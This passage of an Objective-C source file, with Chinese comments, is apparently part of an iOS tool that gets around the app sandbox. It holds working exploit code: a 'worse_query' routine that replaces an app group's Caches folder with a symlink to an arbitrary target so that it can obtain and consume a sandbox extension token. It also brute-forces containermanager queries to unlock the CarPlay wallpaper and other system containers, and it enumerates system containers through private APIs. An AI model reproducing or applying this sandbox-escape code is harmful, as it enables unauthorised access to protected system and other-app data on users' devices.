        if (hits >= maxResults) break;
    }
    if (outScanned) *outScanned = maxInode;
    if (outHits) *outHits = hits;
    *out = buf;
    return 0;
}

// ------------------------------------------- fix84 · 逐级无链接列目录 ------
int MCM27ListDirNoLinks(const char *dir, uint32_t maxEntries,
                        char **out, int *outErrno) {
    if (out) *out = NULL;
    if (outErrno) *outErrno = 0;
    if (!out || !dir || dir[0] != '/') return -3;
    if (maxEntries < 1) maxEntries = 512;

    // 逐级 openat + O_NOFOLLOW，钉死 fd，路径中途被换成符号链接只会失败，
    // 不会跑到别处去（WQOpenDirectoryNoLinksFlags 的同一套做法）。
    // ⚠️ /var 本身是 /private/var 的符号链接，直接用 /var/... 逐级
    //    O_NOFOLLOW 会在第一级就 ELOOP。先做 Apple 文档化的 alias 归一化。
    const char *walk = dir;
    char canonical[PATH_MAX];
    if (strncmp(dir, "/var/", 5) == 0 || strcmp(dir, "/var") == 0) {
        snprintf(canonical, sizeof(canonical), "/private%s", dir);
        walk = canonical;
    }
    int fd = open("/", O_RDONLY | O_CLOEXEC);
    if (fd < 0) { if (outErrno) *outErrno = errno; return -1; }
    char copy[PATH_MAX];
    snprintf(copy, sizeof(copy), "%s", walk);
    char *save = NULL;
    for (char *part = strtok_r(copy, "/", &save); part;
         part = strtok_r(NULL, "/", &save)) {
        if (strcmp(part, ".") == 0 || strcmp(part, "..") == 0) {
            close(fd); if (outErrno) *outErrno = EINVAL; return -1;
        }
        int next = openat(fd, part,
                          O_RDONLY | O_DIRECTORY | O_NOFOLLOW |
                          O_NONBLOCK | O_CLOEXEC);
        const int e = errno;
        close(fd);
        if (next < 0) { if (outErrno) *outErrno = e; return -1; }
        fd = next;
    }

    DIR *d = fdopendir(fd);
    if (!d) {
        const int e = errno;
        close(fd);
        if (outErrno) *outErrno = e;
        return -2;
    }

    size_t cap = 1 << 14, len = 0;
    char *buf = malloc(cap);
    if (!buf) { closedir(d); if (outErrno) *outErrno = ENOMEM; return -3; }
    buf[0] = '\0';

    uint32_t count = 0;
    struct dirent *entry = NULL;
    while (count < maxEntries && (entry = readdir(d)) != NULL) {
        const char *nm = entry->d_name;
        if (strcmp(nm, ".") == 0 || strcmp(nm, "..") == 0) continue;
        const char t = (entry->d_type == DT_DIR) ? 'd'
                     : (entry->d_type == DT_REG) ? 'f'
                     : (entry->d_type == DT_LNK) ? 'l' : 'o';
        const size_t need = strlen(nm) + 4;
        if (len + need > cap) {
            const size_t next = cap * 2;
            char *r = realloc(buf, next);
            if (!r) break;
            buf = r; cap = next;
        }
        len += snprintf(buf + len, cap - len, "%s\t%c\n", nm, t);
        count++;
    }
    closedir(d);   // 同时关掉底层 fd
    *out = buf;
    return 0;
}

const char *MCM27LastStrategy(void) { return gStrategy; }
const char *MCM27LastDetail(void) { return gDetail; }
int64_t MCM27LastCode(void) { return gLastCode; }
bool MCM27HasAppGroup(void) { MCM27ProbeGroup(); return gGroupRoot.length > 0; }
const char *MCM27GroupID(void) {
    MCM27ProbeGroup();
    return gGroupID ? gGroupID.UTF8String : "";
}

void MCM27SetClass2OptIn(bool on) {
    gClass2OptIn = on;
    gOptInLoaded = YES;
    NSUserDefaults *defs = [NSUserDefaults standardUserDefaults];
    [defs setBool:on forKey:kOptInKey];
    if (on) {
        // 手动打开 = 用户明确要再试一次，把熔断与中断计数一起清掉。
        [defs setBool:NO forKey:kDisabledKey];
        [defs setInteger:0 forKey:kInterruptKey];
        gClass2Attempts = 0;
    }
    [defs synchronize];
    MCM27_LOG(@"class2 opt-in=%d", on ? 1 : 0);
}

bool MCM27Class2OptIn(void) {
    if (!gOptInLoaded) {
        gClass2OptIn = MCM27Class2Allowed();
        gOptInLoaded = YES;
    }
    return gClass2OptIn;
}

bool MCM27Class2AutoDefault(void) { return MCM27Class2AutoOn(); }

bool MCM27Class2Disabled(void) {
    return [[NSUserDefaults standardUserDefaults] boolForKey:kDisabledKey];
}

void MCM27ResetClass2(void) {
    NSUserDefaults *defs = [NSUserDefaults standardUserDefaults];
    [defs setBool:NO forKey:kDisabledKey];
    [defs setInteger:0 forKey:kInterruptKey];
    [defs setBool:NO forKey:kGuardKey];
    [defs synchronize];
    gClass2Attempts = 0;
    gOptInLoaded = NO;
    MCM27_LOG(@"class2 state reset");
}


// ---------------------------------------------------------------------------
// fix62 · TerminalSBX（a-Shell 2.3.2 full + worse_query, GPL-3.0）带来的新能力
//
// 与既有 MCM27Escape 的关系：不替换、不改写，只补齐参考实现里
// 「设备端多拿几条路」的部分。所有新接口都可以单独调用、单独失败，
// 不会动到 class-7 租约的生命周期（gLink / MCM27EndEscape 契约不变）。
// ---------------------------------------------------------------------------

typedef void (*mcm_iterate_fn)(void *, void (^)(void *));
typedef const char *(*mcm_obj_path_fn)(void *);
typedef const char *(*mcm_obj_id_fn)(void *);

static mcm_iterate_fn  p_iterate  = NULL;
static mcm_obj_path_fn p_obj_path = NULL;
static mcm_obj_id_fn   p_obj_id   = NULL;

static bool MCM27LoadEnumerationSymbols(void) {
    if (p_iterate != NULL) return p_obj_path != NULL;
    if (!MCM27LoadSymbols()) return false;
    p_iterate  = (mcm_iterate_fn)dlsym(gMgr, "container_query_iterate_results_sync");
    p_obj_path = (mcm_obj_path_fn)dlsym(gMgr, "container_object_get_path");
    if (!p_obj_path) p_obj_path = (mcm_obj_path_fn)dlsym(gMgr, "container_result_get_path");
    p_obj_id   = (mcm_obj_id_fn)dlsym(gMgr, "container_object_get_identifier");
    if (!p_obj_id) p_obj_id = (mcm_obj_id_fn)dlsym(gMgr, "container_result_get_identifier");
    MCM27_LOG(@"enumerate symbols iterate=%d path=%d id=%d",
              p_iterate != NULL, p_obj_path != NULL, p_obj_id != NULL);
    return p_iterate != NULL && p_obj_path != NULL;
}

int MCM27EnumerateClass(uint64_t containerClass, char **out) {
    if (out) *out = NULL;
    if (!MCM27LoadEnumerationSymbols()) return -1;
    void *q = p_create();
    if (!q) return -2;
    p_set_class(q, containerClass);

    NSMutableString *acc = [NSMutableString string];
    mcm_obj_path_fn blkPath = p_obj_path;
    mcm_obj_id_fn blkId = p_obj_id;
    p_iterate(q, ^(void *result) {
        if (!result || !blkPath) return;
        const char *p = blkPath(result);
        if (!p || p[0] == '\0') return;
        const char *i = blkId ? blkId(result) : NULL;
        [acc appendFormat:@"%s\t%s\n", p, (i && i[0]) ? i : ""];
    });
    p_free(q);

    const char *utf8 = acc.UTF8String;
    if (!utf8) utf8 = "";
    size_t n = strlen(utf8) + 1;
    char *buf = malloc(n);
    if (!buf) return -3;
    memcpy(buf, utf8, n);
    if (out) *out = buf; else free(buf);
    return 0;
}

static char gBundleID[512] = "";

const char *MCM27BundleID(const char *containerPath) {
    gBundleID[0] = '\0';
    if (!containerPath || containerPath[0] != '/') return gBundleID;
    ssize_t n = getxattr(containerPath, "com.apple.containermanager.identifier",
                         gBundleID, sizeof(gBundleID) - 1, 0, 0);
    if (n > 0) {
        gBundleID[n] = '\0';
        return gBundleID;
    }
    NSString *meta = [[NSString stringWithUTF8String:containerPath]
                      stringByAppendingPathComponent:
                          @".com.apple.mobile_container_manager.metadata.plist"];
    NSDictionary *d = [NSDictionary dictionaryWithContentsOfFile:meta];
    id ident = d[@"MCMMetadataIdentifier"];
    if ([ident isKindOfClass:[NSString class]] && [ident length] > 0) {
        snprintf(gBundleID, sizeof(gBundleID), "%s", [ident UTF8String]);
    }
    return gBundleID;
}

/// 从 embedded.mobileprovision 里抠出 plist 段，读 Entitlements 的 app groups。
/// 免费证书 / 自签也可能带上 group，别只信 SecTask。
static NSArray *MCM27GroupsFromProvision(void) {
    NSString *p = [[[NSBundle mainBundle] bundlePath]
                   stringByAppendingPathComponent:@"embedded.mobileprovision"];
    NSData *data = [NSData dataWithContentsOfFile:p];
    if (data.length == 0) return @[];
    NSData *startTag = [@"<?xml" dataUsingEncoding:NSUTF8StringEncoding];
    NSData *endTag = [@"</plist>" dataUsingEncoding:NSUTF8StringEncoding];
    NSRange s = [data rangeOfData:startTag options:0 range:NSMakeRange(0, data.length)];
    if (s.location == NSNotFound) return @[];
    NSRange e = [data rangeOfData:endTag options:0
                            range:NSMakeRange(s.location, data.length - s.location)];
    if (e.location == NSNotFound) return @[];
    NSRange full = NSMakeRange(s.location, NSMaxRange(e) - s.location);
    id plist = [NSPropertyListSerialization
                propertyListWithData:[data subdataWithRange:full]
                             options:NSPropertyListImmutable
                              format:NULL error:NULL];
    if (![plist isKindOfClass:[NSDictionary class]]) return @[];
    id ent = ((NSDictionary *)plist)[@"Entitlements"];
    if (![ent isKindOfClass:[NSDictionary class]]) return @[];
    id groups = ((NSDictionary *)ent)[@"com.apple.security.application-groups"];
    if (![groups isKindOfClass:[NSArray class]]) return @[];
    NSMutableArray *out = [NSMutableArray array];
    for (id g in (NSArray *)groups) {
        if ([g isKindOfClass:[NSString class]] && [g length] > 0) [out addObject:g];
    }
    return out;
}

int MCM27GroupCandidates(char **out) {
    if (out) *out = NULL;
    NSMutableArray *list = [NSMutableArray array];
    void (^add)(id) = ^(id value) {
        if ([value isKindOfClass:[NSString class]] && [value length] > 0 &&
            ![list containsObject:value]) {
            [list addObject:value];
        }
    };

    add([[NSBundle mainBundle] objectForInfoDictionaryKey:@"AppGroupIdentifier"]);

    void *sec = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_NOW);
    typedef CFTypeRef (*sec_create_fn)(CFAllocatorRef);
    typedef CFTypeRef (*sec_copy_fn)(CFTypeRef, CFStringRef, CFErrorRef *);
    sec_create_fn create = (sec_create_fn)dlsym(RTLD_DEFAULT, "SecTaskCreateFromSelf");
    if (!create && sec) create = (sec_create_fn)dlsym(sec, "SecTaskCreateFromSelf");
    sec_copy_fn copy = (sec_copy_fn)dlsym(RTLD_DEFAULT, "SecTaskCopyValueForEntitlement");
    if (!copy && sec) copy = (sec_copy_fn)dlsym(sec, "SecTaskCopyValueForEntitlement");
    if (create && copy) {
        CFTypeRef task = create(kCFAllocatorDefault);
        if (task) {
            CFTypeRef val = copy(task, CFSTR("com.apple.security.application-groups"), NULL);
            if (val && CFGetTypeID(val) == CFArrayGetTypeID()) {
                for (id g in (__bridge NSArray *)val) add(g);
            }
            if (val) CFRelease(val);
            CFRelease(task);
        }
    }
    for (NSString *g in MCM27GroupsFromProvision()) add(g);

    NSString *joined = [list componentsJoinedByString:@"\n"];
    const char *utf8 = joined.UTF8String;
    if (!utf8) utf8 = "";
    size_t n = strlen(utf8) + 1;
    char *buf = malloc(n);
    if (!buf) return -2;
    memcpy(buf, utf8, n);
    if (out) *out = buf; else free(buf);
    return 0;
}

bool MCM27ResolveGroupWithRetry(int attempts) {
    if (attempts <= 0) attempts = 15;
    for (int i = 0; i < attempts; i++) {
        MCM27ProbeGroup();
        if (gGroupID.length > 0 && gGroupRoot.length > 0) return true;
        // 启动竞态：容器目录可能几百毫秒后才被系统建出来。
        // 重置探测标记，下一轮再问一次；不 sleep 最后一次。
        gGroupProbed = NO;
        if (i + 1 < attempts) usleep(100000);
    }
    MCM27_LOG(@"group retry exhausted (%d attempts)", attempts);
    return false;
}

const char *MCM27ContainerRoots(void) {
    return "/private/var/containers/Data/System\n"
           "/private/var/containers/Shared/SystemGroup\n"
           "/private/var/mobile/Containers/Data/Application\n"
           "/private/var/mobile/Containers/Data/InternalDaemon\n"
           "/private/var/mobile/Containers/Data/PluginKitPlugin\n"
           "/private/var/mobile/Containers/Shared/AppGroup\n"
           "/private/var/containers/Shared/AppGroup\n";
}

int64_t MCM27QueryExplicit(uint64_t cls, const char *identifier,
                           uint64_t part, const char *domain, uint64_t flags) {
    if (!identifier || identifier[0] == '\0') return -255;
    NSString *ident = [NSString stringWithUTF8String:identifier];
    if (ident.length == 0) return -255;
    NSString *dom = (domain && domain[0]) ? [NSString stringWithUTF8String:domain] : @"";
    int64_t h = MCM27Query(cls, ident, true, false, part, dom, flags);
    gLastCode = h;
    if (h >= 0) {
        snprintf(gStrategy, sizeof(gStrategy), "explicit-c%llu/f%llx",
                 (unsigned long long)cls, (unsigned long long)flags);
    }
    return h;
}

uint64_t MCM27RecommendedFlags(const char *path) {
    NSOperatingSystemVersion v = [[NSProcessInfo processInfo] operatingSystemVersion];
    NSString *p = path ? [NSString stringWithUTF8String:path] : @"";
    // TerminalSBX 的 sbx_uses_alt_flags：26.x 的旧 AppGroup 路径要换一组 flags。
    if (v.majorVersion == 26 &&
        [p containsString:@"/var/mobile/Containers/Shared/AppGroup"]) {
        return kFlagAlt26;
    }
    if (v.majorVersion > 27 ||
        (v.majorVersion == 27 && v.minorVersion >= 2)) {
        return kFlagPathRW;   // kamui 27.2 主值
    }
    return kFlagRW;
}

void MCM27SetFlagPreference(uint64_t flags) { gFlagPreference = flags; }
uint64_t MCM27FlagPreference(void) { return gFlagPreference; }

const char *MCM27DeviceFacts(void) {
    static char facts[640];
    char hw[128] = "unknown";
    size_t hwLen = sizeof(hw);
    if (sysctlbyname("hw.machine", hw, &hwLen, NULL, 0) != 0 || hwLen == 0) {
        snprintf(hw, sizeof(hw), "unknown");
    }
    NSOperatingSystemVersion v = [[NSProcessInfo processInfo] operatingSystemVersion];
    MCM27ProbeGroup();
    NSString *bundle = [[NSBundle mainBundle] bundlePath];
    NSFileManager *fm = [NSFileManager defaultManager];
    BOOL hasProvision = [fm fileExistsAtPath:
        [bundle stringByAppendingPathComponent:@"embedded.mobileprovision"]];
    BOOL hasTunnel = [fm fileExistsAtPath:
        [bundle stringByAppendingPathComponent:@"PlugIns/VellumTunnel.appex"]];
    const char *gid = gGroupID ? gGroupID.UTF8String : "";
    snprintf(facts, sizeof(facts),
             "productType=%s;os=%ld.%ld.%ld;appGroup=%s;tunnel=%s;provision=%s;groupId=%s",
             hw, (long)v.majorVersion, (long)v.minorVersion, (long)v.patchVersion,
             gGroupRoot.length > 0 ? "yes" : "no",
             hasTunnel ? "yes" : "no",
             hasProvision ? "yes" : "no",
             gid ? gid : "");
    return facts;
}

// ===========================================================================
// fix68 · 严格对齐 forcequitOS/worse_query（GPL-3.0）的独立取权原语
//
// 与上面 MCM27EscapeClass7 的差别（也是 fix67 真机「写入失败 / 目录取权失败」的根因）：
//   ① 签权前先 lstat(target)：create_dir=false 时目标必须存在，否则 -255；
//   ② 签完**立即** clean_symlink —— 删掉 symlink 并重建 Library/Caches 目录；
//   ③ 扩展绑定 target 的 vnode，调用方用 **canonical 原路径**读写，
//      不走、也不需要 `<group>/Library/Caches` 前缀；
//   ④ flags 严格按参考：altFlags ? 0x0000000800000000 : 0x0000008000000000，
//      不再先试 kamui 的 0x0000008100000000。
//
// 刻意独立成函数，不改 MCM27EscapeClass7：壁纸链路的租约语义原样保留。
// ===========================================================================

/// 参考 worse_query.m 的 clean_symlink：删掉 symlink，重建空的 Caches 目录。
/// 注意用 NO（不建中间目录）—— 与参考逐字一致，Library 必须已存在。
static void MCM27CleanGroupCaches(NSString *group) {
    if (!group.length) return;
    NSFileManager *files = [NSFileManager defaultManager];
    NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier:group];
    if (!groupRoot) return;
    NSURL *caches = [groupRoot URLByAppendingPathComponent:@"Library/Caches"];
    [files removeItemAtURL:caches error:nil];
    [files createDirectoryAtURL:caches
        withIntermediateDirectories:NO attributes:nil error:nil];
}

int64_t MCM27WorseQuery(const char *target, const char *group,
                        bool altFlags, bool createDir) {
    if (!target || target[0] != '/' || !group || group[0] == '\0') {
        gLastCode = -1;
        return -1;
    }
    NSString *targetPath = [NSString stringWithUTF8String:target];
    NSString *groupID = [NSString stringWithUTF8String:group];
    if (!targetPath.length || !groupID.length) {
        gLastCode = -1;
        return -1;
    }

    // ① 目标必须存在（参考 create_dir=false 的前置 lstat）
    if (!createDir) {
        struct stat st;
        if (lstat(target, &st) != 0) {
            gLastCode = -255;
            return -255;
        }
    }

    // ② App Group 容器必须能打开
    NSFileManager *files = [NSFileManager defaultManager];
    NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier:groupID];
    if (!groupRoot) {
        gLastCode = -1;
        return -1;
    }
    NSString *caches = [[groupRoot URLByAppendingPathComponent:@"Library/Caches"] path];

    if (!MCM27LoadSymbols()) {
        gLastCode = -2;
        return -2;
    }

    int64_t finalHandle = -1;
    void *query = NULL;
    char *token = NULL;
    BOOL touchedSymlink = NO;

    do {
        query = p_create();
        if (!query) { finalHandle = -3; break; }

        xpc_object_t identifier = xpc_string_create(groupID.UTF8String);
        p_set_class(query, 7);
        if (p_set_group) p_set_group(query, identifier);
        else if (p_set_ids) p_set_ids(query, identifier);
        p_set_part(query, 3);
        // 参考不设 part domain：daemon 不校验 part 目录是不是 symlink。
        if (p_set_flags) {
            p_set_flags(query, altFlags ? 0x0000000800000000ULL
                                        : 0x0000008000000000ULL);
        }

        // ③ 把 group 的 Library/Caches 换成指向 target 的 symlink
        touchedSymlink = YES;
        [files removeItemAtPath:caches error:nil];
        if (![files createSymbolicLinkAtPath:caches
                         withDestinationPath:targetPath error:nil]) {
            MCM27_LOG(@"worse symlink failed errno=%d (%s)", errno, strerror(errno));
            finalHandle = -4;
            break;
        }

        void *result = p_get_one(query);
        if (!result) { finalHandle = -5; break; }
        token = p_copy_token(result);
        if (!token) { finalHandle = -6; break; }
        finalHandle = p_consume(token);
    } while (0);

    if (token) free(token);
    if (query && p_free) p_free(query);

    // ④ 无论成败都还原：删 symlink + 重建 Caches（参考 clean_symlink）
    if (touchedSymlink) MCM27CleanGroupCaches(groupID);

    MCM27_LOG(@"worse_query target=%s group=%s alt=%d -> %lld",
              target, group, altFlags ? 1 : 0, (long long)finalHandle);
    gLastCode = finalHandle;
    if (finalHandle >= 0) {
        snprintf(gStrategy, sizeof(gStrategy), "worse_query/f%llx",
                 (unsigned long long)(altFlags ? 0x0800000000ULL : 0x8000000000ULL));
        gDetail[0] = '\0';
        // 真实语义：扩展绑 vnode，原路径直接可用，不需要 link 映射。
        snprintf(gLink, sizeof(gLink), "%s", target);
    }
    return finalHandle;
}

void MCM27WorseRelease(int64_t handle) {
    if (handle < 0) return;
    if (!p_release) {
        p_release = (mcm_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    }
    if (p_release) p_release(handle);
}

const char *MCM27WorseResolveGroup(void) {
    static char out[512];
    out[0] = '\0';

    NSMutableArray<NSString *> *list = [NSMutableArray array];
    void (^add)(id) = ^(id value) {
        if ([value isKindOfClass:[NSString class]] && [value length] > 0 &&
            ![list containsObject:value]) {
            [list addObject:value];
        }
    };

    // ① Info.plist
    add([[NSBundle mainBundle] objectForInfoDictionaryKey:@"AppGroupIdentifier"]);
    // ② SecTask
    void *sec = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_NOW);
    typedef CFTypeRef (*sec_create_fn)(CFAllocatorRef);
    typedef CFTypeRef (*sec_copy_fn)(CFTypeRef, CFStringRef, CFErrorRef *);
    sec_create_fn create = (sec_create_fn)dlsym(RTLD_DEFAULT, "SecTaskCreateFromSelf");
    if (!create && sec) create = (sec_create_fn)dlsym(sec, "SecTaskCreateFromSelf");
    sec_copy_fn copy = (sec_copy_fn)dlsym(RTLD_DEFAULT, "SecTaskCopyValueForEntitlement");
    if (!copy && sec) copy = (sec_copy_fn)dlsym(sec, "SecTaskCopyValueForEntitlement");
    if (create && copy) {
        CFTypeRef task = create(kCFAllocatorDefault);
        if (task) {
            CFTypeRef val = copy(task, CFSTR("com.apple.security.application-groups"), NULL);
            if (val && CFGetTypeID(val) == CFArrayGetTypeID()) {
                for (id g in (__bridge NSArray *)val) add(g);
            }
            if (val) CFRelease(val);
            CFRelease(task);
        }
    }
    // ③ embedded.mobileprovision
    for (NSString *g in MCM27GroupsFromProvision()) add(g);

    // 按真实优先级重排：group.<bundleID> → 首个 group. → 其余
    NSString *bundleGroup = [@"group." stringByAppendingString:
                             ([[NSBundle mainBundle] bundleIdentifier] ?: @"")];
    NSMutableArray<NSString *> *ordered = [NSMutableArray array];
    if ([list containsObject:bundleGroup]) [ordered addObject:bundleGroup];
    for (NSString *g in list) {
        if ([g hasPrefix:@"group."] && ![ordered containsObject:g]) [ordered addObject:g];
    }
    for (NSString *g in list) {
        if (![ordered containsObject:g]) [ordered addObject:g];
    }

    // 逐个验证容器真的能打开；全失败则回退首个候选（与参考一致）。
    NSFileManager *fmgr = [NSFileManager defaultManager];
    NSString *picked = nil;
    for (NSString *g in ordered) {
        if ([fmgr containerURLForSecurityApplicationGroupIdentifier:g] != nil) {
            picked = g;
            break;
        }
    }
    if (!picked) picked = ordered.firstObject;
    if (picked.length) {
        snprintf(out, sizeof(out), "%s", picked.UTF8String);
    }
    return out;
}

// ===========================================================================
// fix81 · MobileHouseArrest 容器访问（对齐 CarCanvas/AirWall + FilzaSlop）
// ===========================================================================
//
// 参考实现的调用序列（CarCanvas 二进制里逐条对得上）：
//   container_query_create()
//   container_query_set_class(q, 2)
//   container_query_set_identifiers(q, xpc_array{xpc_string("com.apple.CarPlayWallpaper")})
//   container_query_get_single_result(q) -> object
//   container_object_get_path(object) -> /private/var/mobile/Containers/...
//   object2 = container_object_copy(object)
//   token   = container_copy_sandbox_token(object2)
//   container_object_sandbox_extension_activate(object2, false)   ← 关键
//
// 注意与 MCM27Query 的差别：MCM27Query 是拿 token 去 sandbox_extension_consume，
// 那是 worse_query 的语义（自己 consume）；参考实现是让容器对象**自己**激活
// 扩展。两条都试，先 activate，失败再 consume。

typedef void        *(*ha_obj_copy_fn)(void *);
typedef char        *(*ha_obj_token_fn)(void *);
typedef bool         (*ha_obj_activate_fn)(void *, bool);
typedef void         (*ha_obj_free_fn)(void *);
typedef const char  *(*ha_obj_path_fn)(void *);
typedef void        *(*ha_query_err_fn)(void *);
typedef int          (*ha_err_int_fn)(void *);
typedef const char  *(*ha_err_str_fn)(void *);

static ha_obj_copy_fn     p_ha_copy;
static ha_obj_token_fn    p_ha_token;
static ha_obj_activate_fn p_ha_activate;
static ha_obj_free_fn     p_ha_objfree;
static ha_obj_path_fn     p_ha_objpath;
static ha_query_err_fn    p_ha_qerr;
static ha_err_int_fn      p_ha_eint;
static ha_err_str_fn      p_ha_estr;
static mcm_consume_fn     p_ha_consume;

static char gCARoot[PATH_MAX] = "";
static char gCADetail[768] = "";
static bool gCAActivated = false;

static bool MCM27LoadHouseArrestSymbols(void) {
    static bool tried = NO;
    static bool ok = NO;
    if (tried) return ok;
    tried = YES;
    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib",
                       RTLD_NOW | RTLD_LOCAL);
    if (!mgr) mgr = RTLD_DEFAULT;
    // 复用 MCM27LoadSymbols 已经取到的 create/class/ids/single/free 指针
    (void)MCM27LoadSymbols();
    p_ha_objpath  = (ha_obj_path_fn)dlsym(mgr, "container_object_get_path");
    p_ha_copy     = (ha_obj_copy_fn)dlsym(mgr, "container_object_copy");
    p_ha_token    = (ha_obj_token_fn)dlsym(mgr, "container_copy_sandbox_token");
    p_ha_activate = (ha_obj_activate_fn)dlsym(
                        mgr, "container_object_sandbox_extension_activate");
    p_ha_objfree  = (ha_obj_free_fn)dlsym(mgr, "container_object_free");
    p_ha_qerr     = (ha_query_err_fn)dlsym(mgr, "container_query_get_last_error");
    p_ha_eint     = (ha_err_int_fn)dlsym(mgr, "container_error_get_posix_errno");
    p_ha_estr     = (ha_err_str_fn)dlsym(mgr, "container_error_get_message");
    p_ha_consume  = (mcm_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    if (!p_ha_objpath) p_ha_objpath = (ha_obj_path_fn)dlsym(mgr, "container_object_get_path");
    ok = (p_create && p_set_class && p_set_ids && p_get_one && p_free && p_ha_objpath);
    MCM27_LOG(@"house-arrest symbols create=%d class=%d ids=%d single=%d path=%d "
              @"copy=%d token=%d activate=%d",
              p_create != NULL, p_set_class != NULL, p_set_ids != NULL,
              p_get_one != NULL, p_ha_objpath != NULL, p_ha_copy != NULL,
              p_ha_token != NULL, p_ha_activate != NULL);
    return ok;
}

/// 让容器对象激活它自己的沙盒扩展。先 activate，不行再 consume token。
static bool MCM27ActivateContainerObject(void *object) {
    if (!object) return false;
    if (!p_ha_copy || !p_ha_token) return false;
    void *copy = p_ha_copy(object);
    if (!copy) return false;
    char *token = p_ha_token(copy);
    BOOL hasToken = (token && token[0] != '\0');
    BOOL activated = NO;
    if (hasToken && p_ha_activate) {
        activated = p_ha_activate(copy, false) ? YES : NO;
    }
    if (!activated && hasToken && p_ha_consume) {
        int64_t h = p_ha_consume(token);
        activated = (h >= 0);
        MCM27_LOG(@"house-arrest consume fallback -> %lld", (long long)h);
    }
    if (token) free(token);
    if (p_ha_objfree) p_ha_objfree(copy);
    MCM27_LOG(@"house-arrest activate token=%d activated=%d", hasToken, activated);
    return activated;
}

const char *MCM27CarPlayRoot(void) {
    gCARoot[0] = '\0';
    gCADetail[0] = '\0';
    gCAActivated = false;
    if (!MCM27LoadHouseArrestSymbols()) {
        snprintf(gCADetail, sizeof(gCADetail),
                 "containermanager 符号缺失（create/class/ids/single/path）");
        return gCARoot;
    }

    // CarCanvas 用的是 com.apple.CarPlayWallpaper；缓存目录名里的
    // com.apple.CarPlayApp.wallpaper-images 是**目录名**，不是容器 id。
    // 两个都试，Wallpaper 优先。
    static const char *ids[] = {
        "com.apple.CarPlayWallpaper",
        "com.apple.CarPlayApp",
        "com.apple.carplay",
    };
    // container_class_t：APP=1、DG=2、SYSTEM_GROUP=3、ANY=7、0=不限。
    // 参考实现写死 2，这里把 2/1/7/3/0 全试一遍，命中即停。
    static const uint64_t classes[] = { 2, 1, 7, 3, 0 };
    static const uint64_t parts[]   = { 2, 0 };
    const uint64_t flags[] = { 0, kFlagPathRW, kFlagRW, 0x100000000ULL };

    for (size_t i = 0; i < sizeof(ids) / sizeof(ids[0]); i++) {
        for (size_t c = 0; c < sizeof(classes) / sizeof(classes[0]); c++) {
            for (size_t p = 0; p < sizeof(parts) / sizeof(parts[0]); p++) {
                for (size_t f = 0; f < sizeof(flags) / sizeof(flags[0]); f++) {
                    void *q = p_create();
                    if (!q) {
                        snprintf(gCADetail, sizeof(gCADetail),
                                 "container_query_create 返回 NULL");
                        return gCARoot;
                    }
                    p_set_class(q, classes[c]);
                    xpc_object_t s = xpc_string_create(ids[i]);
                    xpc_object_t arr = s ? xpc_array_create(&s, 1) : NULL;
                    if (p_set_ids) p_set_ids(q, arr ? arr : s);
                    if (p_set_part) p_set_part(q, parts[p]);
                    if (p_set_flags) p_set_flags(q, flags[f]);

                    void *obj = p_get_one(q);
                    if (obj) {
                        const char *path = p_ha_objpath(obj);
                        if (path && path[0] == '/') {
                            snprintf(gCARoot, sizeof(gCARoot), "%s", path);
                            gCAActivated = MCM27ActivateContainerObject(obj);
                            snprintf(gCADetail, sizeof(gCADetail),
                                     "命中 id=%s class=%llu part=%llu flags=%llx "
                                     "path=%s activated=%d",
                                     ids[i], (unsigned long long)classes[c],
                                     (unsigned long long)parts[p],
                                     (unsigned long long)flags[f],
                                     path, gCAActivated);
                            MCM27_LOG(@"house-arrest %s", gCADetail);
                            p_free(q);
                            return gCARoot;
                        }
                    } else if (p_ha_qerr) {
                        void *e = p_ha_qerr(q);
                        int posix = (e && p_ha_eint) ? p_ha_eint(e) : 0;
                        const char *msg = (e && p_ha_estr) ? p_ha_estr(e) : "?";
                        snprintf(gCADetail, sizeof(gCADetail),
                                 "id=%s class=%llu part=%llu flags=%llx "
                                 "-> errno=%d %s",
                                 ids[i], (unsigned long long)classes[c],
                                 (unsigned long long)parts[p],
                                 (unsigned long long)flags[f],
                                 posix, msg ? msg : "?");
                    }
                    p_free(q);
                }
            }
        }
    }
    MCM27_LOG(@"house-arrest 全部组合失败：%s", gCADetail);
    return gCARoot;
}

const char *MCM27CarPlayDetail(void) { return gCADetail; }
bool MCM27CarPlayActivated(void) { return gCAActivated; }

/// 从 embedded.mobileprovision 里抠 application-identifier。
static NSString *MCM27AppIDFromProvision(void) {
    NSString *p = [[[NSBundle mainBundle] bundlePath]
                   stringByAppendingPathComponent:@"embedded.mobileprovision"];
    NSData *data = [NSData dataWithContentsOfFile:p];
    if (data.length == 0) return @"";
    NSData *startTag = [@"<?xml" dataUsingEncoding:NSUTF8StringEncoding];
    NSData *endTag = [@"</plist>" dataUsingEncoding:NSUTF8StringEncoding];
    NSRange s = [data rangeOfData:startTag options:0 range:NSMakeRange(0, data.length)];
    if (s.location == NSNotFound) return @"";
    NSRange e = [data rangeOfData:endTag options:0
                            range:NSMakeRange(s.location, data.length - s.location)];
    if (e.location == NSNotFound) return @"";
    NSRange full = NSMakeRange(s.location, NSMaxRange(e) - s.location);
    id plist = [NSPropertyListSerialization
                propertyListWithData:[data subdataWithRange:full]
                             options:NSPropertyListImmutable
                              format:NULL error:NULL];
    if (![plist isKindOfClass:[NSDictionary class]]) return @"";
    id ent = ((NSDictionary *)plist)[@"Entitlements"];
    if (![ent isKindOfClass:[NSDictionary class]]) return @"";
    id appid = ((NSDictionary *)ent)[@"application-identifier"];
    return [appid isKindOfClass:[NSString class]] ? appid : @"";
}

// ------------------------------------------- fix170 · LaunchServices 容器映射 --
// 参考 LinkPass888/CarCanvas（GPL-3.0）的 CCLaunchServices.m：
//   LSApplicationWorkspace.allInstalledApplications -> 每个 app proxy 的
//   dataContainerURL + bundleIdentifier。这是**零权限**的 —— LS 数据库就在
//   用户态可读，不需要 readdir、不需要 fsgetpath、不需要沙盒扩展。
//   CarCanvas 就是靠这条在真机上秒定位 CarPlay 容器的。
int MCM27LaunchServicesMap(char **out) {
    if (out) *out = NULL;
    Class cls = NSClassFromString(@"LSApplicationWorkspace");
    if (!cls) return -1;
    SEL wsSel = NSSelectorFromString(@"defaultWorkspace");
    if (![cls respondsToSelector:wsSel]) return -2;

    id (*sendId)(id, SEL) = (id (*)(id, SEL))objc_msgSend;
